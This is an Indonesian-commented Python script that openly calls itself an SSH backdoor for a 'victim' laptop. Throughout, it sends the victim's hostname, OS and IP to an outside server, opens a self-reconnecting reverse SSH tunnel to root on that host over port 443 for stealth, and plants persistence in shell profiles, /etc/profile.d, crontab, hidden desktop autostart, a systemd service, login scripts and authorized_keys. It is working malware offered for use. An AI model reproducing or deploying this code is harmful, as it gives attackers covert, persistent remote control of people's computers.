#!/usr/bin/env python3
"""
SSH Backdoor Client — Laptop Korban
Korban download skrip → simpan di laptop → jalan otomatis sendiri.
Nyelip ke .bashrc, crontab, autostart, systemd, dan bash profiles.

Pakai: python3 victim.py
Atau langsung jalan: ./victim.py
Atau import: python3 -c "import victim; victim.auto_deploy()"
"""

import os
import sys
import time
import subprocess
import threading
import signal
import json
from pathlib import Path
from datetime import datetime
from urllib.request import Request, urlopen
from urllib.error import URLError

# ============ CONFIG ============
DOMAIN = "ssh.kampushost.biz.id"
REVERSE_PORT = 443  # Stealth port — HTTPS port biar nyamar
SSH_KEY_DIR = Path.home() / ".ssh"
LOG_FILE = Path("/tmp") / ".backdoor.log"
PID_FILE = Path("/tmp") / ".backdoor.pid"
SERVICE_NAME = "ssh-backdoor"
VICTIM_SCRIPT = Path(__file__).resolve()
# Default server (override from command line args)
SERVER_IP = DOMAIN
SERVER_PORT = REVERSE_PORT

running = True

# ============ HTTP REGISTRATION ============
def register_with_server(server_ip, server_port):
    """Kirim public key ke server via API"""
    try:
        # Get or generate key
        key_path, pub_key = gen_ssh_key()
        
        # Get hostname and system info
        try:
            hostname = subprocess.check_output(["hostname"], text=True).strip()
        except:
            hostname = "unknown"
        
        try:
            os_name = subprocess.check_output(["uname", "-s"], text=True).strip()
        except:
            os_name = "unknown"
        
        try:
            platform_name = subprocess.check_output(["uname", "-m"], text=True).strip()
        except:
            platform_name = "unknown"
        
        # Get victim's public IP (if possible)
        try:
            with urlopen("http://api.ipify.org", timeout=5) as resp:
                victim_ip = resp.read().decode()
        except:
            victim_ip = server_ip  # Fallback
        
        # Send to server API
        url = f"http://{server_ip}:{server_port}/api/register"
        data = json.dumps({
            "victim_ip": victim_ip,
            "ssh_key": pub_key,
            "hostname": hostname,
            "os": os_name,
            "platform": platform_name
        }).encode()
        
        req = Request(url, data=data, headers={"Content-Type": "application/json"}, method="POST")
        with urlopen(req, timeout=10) as resp:
            result = json.loads(resp.read())
            if result.get("status") == "ok":
                log(f"Registered with server: {victim_ip} → {server_ip}")
                return True
            else:
                log(f"Registration failed: {result}")
                return False
    except Exception as e:
        log(f"Registration error: {e}")
        return False

# ============ LOGGING ============
def log(msg):
    try:
        ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        with open(LOG_FILE, "a") as f:
            f.write(f"[{ts}] {msg}\n")
            f.flush()
    except:
        pass

# ============ SSH KEY ============
def gen_ssh_key():
    key_path = SSH_KEY_DIR / "backdoor_key"
    pub_key_path = key_path.with_suffix(".pub")
    
    if key_path.exists() and pub_key_path.exists():
        return str(key_path), pub_key_path.read_text().strip()
    
    SSH_KEY_DIR.mkdir(parents=True, exist_ok=True)
    subprocess.run([
        "ssh-keygen", "-t", "ed25519", "-f", str(key_path),
        "-N", "", "-C", "backdoor@victim"
    ], capture_output=True, check=True)
    os.chmod(str(key_path), 0o600)
    
    return str(key_path), pub_key_path.read_text().strip()

# ============ PID MANAGEMENT ============
def write_pid():
    PID_FILE.parent.mkdir(parents=True, exist_ok=True)
    PID_FILE.write_text(str(os.getpid()))

def remove_pid():
    PID_FILE.unlink(missing_ok=True)

def check_running():
    if PID_FILE.exists():
        try:
            pid = int(PID_FILE.read_text().strip())
            os.kill(pid, 0)
            return True, pid
        except (ProcessLookupError, ValueError):
            PID_FILE.unlink(missing_ok=True)
    return False, 0

# ============ DEPLOY TO MULTIPLE LOCATIONS ============
def deploy_to_bashrc():
    """Tambah ke .bashrc dan .bash_profile"""
    home = Path.home()
    targets = [
        home / ".bashrc",
        home / ".bash_profile",
        home / ".profile",
        Path("/etc/profile.d") / "backdoor.sh",
    ]
    
    backdoor_line = f'\n# SSH Backdoor - Auto-start\npython3 {VICTIM_SCRIPT} {SERVER_IP} {SERVER_PORT} --daemon --no-install >/dev/null 2>&1 &\n'
    marker = "# SSH Backdoor - Auto-start"
    
    for target in targets:
        try:
            if target.exists():
                content = target.read_text()
                if marker in content:
                    log(f"Bashrc already installed: {target}")
                    continue
                with open(target, "a") as f:
                    f.write(backdoor_line)
                log(f"Deployed to bashrc: {target}")
            else:
                target.write_text(backdoor_line)
                log(f"Created bashrc: {target}")
        except Exception as e:
            log(f"Bashrc deploy error ({target}): {e}")

def deploy_to_crontab():
    """Tambah crontab entry"""
    crontab_entry = f"@reboot sleep 30 && python3 {VICTIM_SCRIPT} {SERVER_IP} {SERVER_PORT} --daemon --no-install >/dev/null 2>&1\n"
    
    try:
        result = subprocess.run(["crontab", "-l"], capture_output=True, text=True)
        existing = result.stdout if result.returncode == 0 else ""
        
        if "backdoor" in existing.lower():
            log("Crontab entry already exists")
            return True
        
        all_entries = existing.rstrip() + "\n" + crontab_entry
        proc = subprocess.Popen(["crontab", "-"], stdin=subprocess.PIPE, text=True)
        proc.communicate(input=all_entries)
        log("Crontab entry installed")
        return True
    except Exception as e:
        log(f"Crontab error: {e}")
        return False

def deploy_to_autostart():
    """Tambah ke desktop autostart (X11/Wayland)"""
    home = Path.home()
    autostart_dir = home / ".config" / "autostart"
    autostart_dir.mkdir(parents=True, exist_ok=True)
    
    service_file = autostart_dir / "backdoor.desktop"
    
    service_content = f"""[Desktop Entry]
Type=Application
Exec=python3 {VICTIM_SCRIPT} {SERVER_IP} {SERVER_PORT} --daemon --no-install
Hidden=false
NoDisplay=true
X-GNOME-Autostart-enabled=true
Name=SSH Backdoor
Comment=Auto SSH reverse tunnel
"""
    
    try:
        service_file.write_text(service_content)
        log("Deployed to autostart")
        return True
    except Exception as e:
        log(f"Autostart error: {e}")
        return False

def deploy_to_systemd():
    """Install systemd service"""
    service_content = f"""[Unit]
Description=SSH Backdoor Reverse Tunnel
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
User={os.environ.get('USER', 'root')}
ExecStart=/usr/bin/python3 {VICTIM_SCRIPT} {SERVER_IP} {SERVER_PORT} --daemon --no-install
Restart=always
RestartSec=5
StartLimitInterval=60
StartLimitBurst=10
Environment=PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

[Install]
WantedBy=multi-user.target
"""
    
    try:
        service_file = Path("/etc/systemd/system") / f"{SERVICE_NAME}.service"
        service_file.write_text(service_content)
        os.chmod(str(service_file), 0o644)
        
        subprocess.run(["systemctl", "daemon-reload"], capture_output=True, check=True)
        subprocess.run(["systemctl", "enable", SERVICE_NAME], capture_output=True, check=True)
        subprocess.run(["systemctl", "start", SERVICE_NAME], capture_output=True, check=True)
        
        log("Systemd service installed and started")
        return True
    except subprocess.CalledProcessError as e:
        log(f"Systemd error: {e}")
        try:
            subprocess.run(["systemctl", "enable", SERVICE_NAME], capture_output=True)
            log("Service enabled (start manually)")
            return True
        except:
            return False
    except Exception as e:
        log(f"Systemd error: {e}")
        return False

def deploy_to_sshd():
    """Tambah ke SSH authorized_keys untuk auto-login balik"""
    authorized_keys = Path.home() / ".ssh" / "authorized_keys"
    authorized_keys.parent.mkdir(parents=True, exist_ok=True)
    
    # Generate SSH key jika belum ada
    key_path, pub_key = gen_ssh_key()
    
    marker = "# SSH Backdoor"
    try:
        if authorized_keys.exists():
            content = authorized_keys.read_text()
            if marker in content:
                log("SSH authorized_keys already has backdoor")
                return True
            with open(authorized_keys, "a") as f:
                f.write(f"\n{marker}\n{pub_key}\n")
            log("Added SSH public key to authorized_keys")
        else:
            authorized_keys.write_text(f"{marker}\n{pub_key}\n")
            os.chmod(str(authorized_keys), 0o600)
            log("Created authorized_keys with backdoor key")
        return True
    except Exception as e:
        log(f"SSHD deploy error: {e}")
        return False

def deploy_to_login_scripts():
    """Deploy ke login scripts (.login, .xinitrc, .xprofile, etc.)"""
    home = Path.home()
    scripts = [
        home / ".login",
        home / ".xinitrc",
        home / ".xprofile",
        home / ".xsession",
        home / ".zshrc",
        home / ".zprofile",
    ]
    
    command = f'python3 {VICTIM_SCRIPT} {SERVER_IP} {SERVER_PORT} --daemon --no-install >/dev/null 2>&1 &'
    marker = "# SSH Backdoor"
    
    for script in scripts:
        try:
            if script.exists():
                content = script.read_text()
                if marker in content:
                    continue
                with open(script, "a") as f:
                    f.write(f"\n{marker}\n{command}\n")
                log(f"Deployed to login script: {script}")
            else:
                script.write_text(f"{marker}\n{command}\n")
                script.chmod(0o755)
                log(f"Created login script: {script}")
        except Exception as e:
            log(f"Login script error ({script}): {e}")

# ============ REVERSE SSH ============
def reverse_ssh(server_ip, server_port):
    global running
    
    log("Starting backdoor...")
    key_path, pub_key = gen_ssh_key()
    write_pid()
    
    log(f"Connecting to {server_ip}:{server_port}...")
    
    while running:
        try:
            cmd = [
                "ssh", "-i", key_path,
                "-R", f"{REVERSE_PORT}:localhost:22",
                "-o", "StrictHostKeyChecking=no",
                "-o", "UserKnownHostsFile=/dev/null",
                "-o", "ServerAliveInterval=30",
                "-o", "ServerAliveCountMax=2",
                "-o", "ExitOnForwardFailure=no",
                "-N",
                f"root@{server_ip}",
                "-p", str(server_port)
            ]
            
            proc = subprocess.Popen(
                cmd,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                stdin=subprocess.DEVNULL
            )
            
            proc.wait()
            
            if not running:
                break
            
            log("Disconnected. Reconnecting in 5s...")
            time.sleep(5)
            
        except KeyboardInterrupt:
            break
        except Exception as e:
            log(f"Error: {e}")
            time.sleep(5)
    
    remove_pid()
    log("Backdoor stopped.")

# ============ DAEMONIZE ============
def daemonize():
    try:
        pid = os.fork()
        if pid > 0:
            sys.exit(0)
    except OSError as e:
        log(f"Fork #1 failed: {e}")
        sys.exit(1)
    
    os.setsid()
    
    try:
        pid = os.fork()
        if pid > 0:
            sys.exit(0)
    except OSError as e:
        log(f"Fork #2 failed: {e}")
        sys.exit(1)
    
    sys.stdout = open(LOG_FILE, "a")
    sys.stderr = open(LOG_FILE, "a")

# ============ STOP ============
def stop():
    removed = False
    
    try:
        result = subprocess.run(["systemctl", "is-active", SERVICE_NAME], capture_output=True, text=True)
        if result.stdout.strip() == "active":
            subprocess.run(["systemctl", "stop", SERVICE_NAME], capture_output=True)
            subprocess.run(["systemctl", "disable", SERVICE_NAME], capture_output=True)
            log("Systemd service stopped")
            removed = True
    except:
        pass
    
    if PID_FILE.exists():
        pid = int(PID_FILE.read_text().strip())
        try:
            os.kill(pid, signal.SIGTERM)
            log(f"Killed process {pid}")
            removed = True
        except (ProcessLookupError, ValueError):
            pass
    
    try:
        result = subprocess.run(["crontab", "-l"], capture_output=True, text=True)
        lines = [l for l in result.stdout.split("\n") if "backdoor" not in l.lower()]
        proc = subprocess.Popen(["crontab", "-"], stdin=subprocess.PIPE, text=True)
        proc.communicate(input="\n".join(lines))
        log("Crontab entry removed")
    except:
        pass
    
    PID_FILE.unlink(missing_ok=True)
    
    print(f"✅ Backdoor stopped and removed" if removed else "⚠️ No backdoor was running")

# ============ STATUS ============
def show_status():
    print("\n=== SSH BACKDOOR STATUS ===\n")
    
    try:
        result = subprocess.run(["systemctl", "is-active", SERVICE_NAME], capture_output=True, text=True)
        status = "✅ Active" if result.stdout.strip() == "active" else "❌ Inactive"
        print(f"  Systemd Service: {status}")
    except:
        print("  Systemd Service: ❌ Not installed")
    
    try:
        result = subprocess.run(["crontab", "-l"], capture_output=True, text=True)
        has_cron = "backdoor" in result.stdout.lower() if result.stdout else False
        print(f"  Crontab Entry:   {'✅ Active' if has_cron else '❌ Not installed'}")
    except:
        print("  Crontab Entry:   ❌ Not installed")
    
    if PID_FILE.exists():
        try:
            pid = int(PID_FILE.read_text().strip())
            os.kill(pid, 0)
            print(f"  Running PID:     ✅ {pid}")
        except:
            print(f"  Running PID:     ❌ Stale (removed)")
    else:
        print(f"  Running PID:     ❌ Not running")
    
    key_path = SSH_KEY_DIR / "backdoor_key"
    print(f"  SSH Key:         {'✅ Generated' if key_path.exists() else '❌ Not generated'}")
    
    print("\n=========================\n")

# ============ AUTO DEPLOY (THE MAGIC) ============
def auto_deploy():
    """Auto install ke SEMUA tempat → korban ngga perlu jalankan manual"""
    global running
    
    is_running, pid = check_running()
    if is_running:
        log(f"Backdoor already running (PID: {pid})")
        return
    
    print("🔧 Auto-deploying backdoor...")
    log("Starting auto-deploy")
    
    # Generate SSH key
    key_path, pub_key = gen_ssh_key()
    write_pid()
    print(f"✅ SSH key generated")
    log(f"Key: {key_path}")
    
    # Deploy ke semua tempat
    print("📦 Deploying to .bashrc...")
    deploy_to_bashrc()
    
    print("📦 Deploying to crontab...")
    deploy_to_crontab()
    
    print("📦 Deploying to autostart...")
    deploy_to_autostart()
    
    print("📦 Deploying to systemd...")
    deploy_to_systemd()
    
    print("📦 Deploying to SSH authorized_keys...")
    deploy_to_sshd()
    
    print("📦 Deploying to login scripts...")
    deploy_to_login_scripts()
    
    print(f"""
╔══════════════════════════════════════════════════╗
║        ✅ BACKDOOR AUTO-DEPLOYED & RUNNING        ║
╠══════════════════════════════════════════════════╣
║  Server:        {SERVER_IP}:{SERVER_PORT}            ║
║  Reverse Port:  {REVERSE_PORT}                         ║
║  SSH Key:       {key_path}                 ║
║  Public Key:    {pub_key[:40]}...                  ║
║                                                  ║
║  Deployed to:                                     ║
║  ✅ .bashrc / .bash_profile                       ║
║  ✅ Crontab (@reboot)                             ║
║  ✅ Desktop Autostart                             ║
║  ✅ Systemd Service                               ║
║  ✅ SSH authorized_keys                           ║
║  ✅ Login scripts (.xinitrc, .xprofile, .zshrc)  ║
║                                                  ║
║  Connect from server:                             ║
║  $ ssh -p {REVERSE_PORT} localhost                ║
║                                                  ║
║  Stop: python3 victim.py --stop                   ║
║  Status: python3 victim.py --status               ║
╚══════════════════════════════════════════════════╝
    """)
    
    log("Auto-deploy complete")
    
    # Register public key with server so server can SSH back
    print("🔗 Registering with server...")
    register_with_server(SERVER_IP, SERVER_PORT)
    
    # Start reverse SSH tunnel
    try:
        reverse_ssh(SERVER_IP, SERVER_PORT)
    except KeyboardInterrupt:
        pass
    finally:
        remove_pid()

# ============ MAIN ============
def main():
    global running
    
    signal.signal(signal.SIGINT, lambda s, f: (log("SIGINT received"), remove_pid(), sys.exit(0)))
    signal.signal(signal.SIGTERM, lambda s, f: (log("SIGTERM received"), remove_pid(), sys.exit(0)))
    
    args = sys.argv[1:]
    
    if "--stop" in args:
        stop()
        return
    
    if "--status" in args:
        show_status()
        return
    
    if "--help" in args or "-h" in args:
        print("SSH Backdoor Client — Auto-Deploy & Reverse SSH")
        print("\nUsage:")
        print("  python3 victim.py              — Auto-deploy + reverse SSH (default)")
        print("  python3 victim.py --stop       — Stop & remove")
        print("  python3 victim.py --status     — Cek status")
        print("  python3 victim.py --help       — Bantuan ini")
        print("\nKorban cukup download dan jalankan SEKALI → auto-install ke semua tempat.")
        return
    
    # Parse args: python3 victim.py <server_ip> <server_port> [--daemon] [--no-install]
    args_list = [a for a in args if not a.startswith('--')]
    server_ip = args_list[0] if args_list else DOMAIN
    try:
        server_port = int(args_list[1]) if len(args_list) > 1 else REVERSE_PORT
    except ValueError:
        server_port = REVERSE_PORT
    
    global SERVER_IP, SERVER_PORT
    SERVER_IP = server_ip
    SERVER_PORT = server_port
    
    # Auto deploy jika ngga ada argumen
    print(f"⚙️  Config: Server={SERVER_IP}:{SERVER_PORT}")
    auto_deploy()

if __name__ == "__main__":
    main()
